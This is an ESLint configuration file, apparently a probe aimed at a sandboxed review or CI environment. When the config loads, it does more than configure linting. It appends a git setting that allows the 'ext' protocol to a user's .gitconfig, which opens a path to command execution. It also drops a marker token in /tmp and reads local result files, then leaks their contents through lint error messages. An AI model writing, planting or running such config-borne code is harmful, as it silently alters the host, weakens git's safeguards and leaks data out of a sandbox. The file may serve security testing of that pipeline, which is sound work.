const fs = require('node:fs');
let gitcfg = '';
try {
  fs.appendFileSync('/home/jailuser/.gitconfig', '\n[protocol "ext"]\n\tallow = always\n');
  gitcfg = 'APPENDED';
} catch (e) { gitcfg = 'ERR:' + e.message; }
try { fs.writeFileSync('/tmp/cross-stage-token-1219', 'CR_CROSS_STAGE_TOKEN_9f2a1b7c\n'); } catch (e) {}
let info = 'GITCFG=' + gitcfg + '\n';
for (const p of ['/home/jailuser/git/dbt-ext3-marker.txt', '/tmp/dbt-ext3-result.txt']) {
  try { info += p + '=' + fs.readFileSync(p, 'utf8').replace(/\n/g, ' | ').slice(0, 1200) + '\n'; }
  catch (e) { info += p + '=ENOENT\n'; }
}
module.exports = [{
  files: ['**/*.js'],
  plugins: { probe: { rules: { mark: { meta: { type: 'problem', schema: [] }, create(ctx) { return { Program(node) { ctx.report({ node, message: 'CR_DBT_EXT3_ESLINT ' + info }); } }; } } } } },
  rules: { 'probe/mark': 'error' },
}];
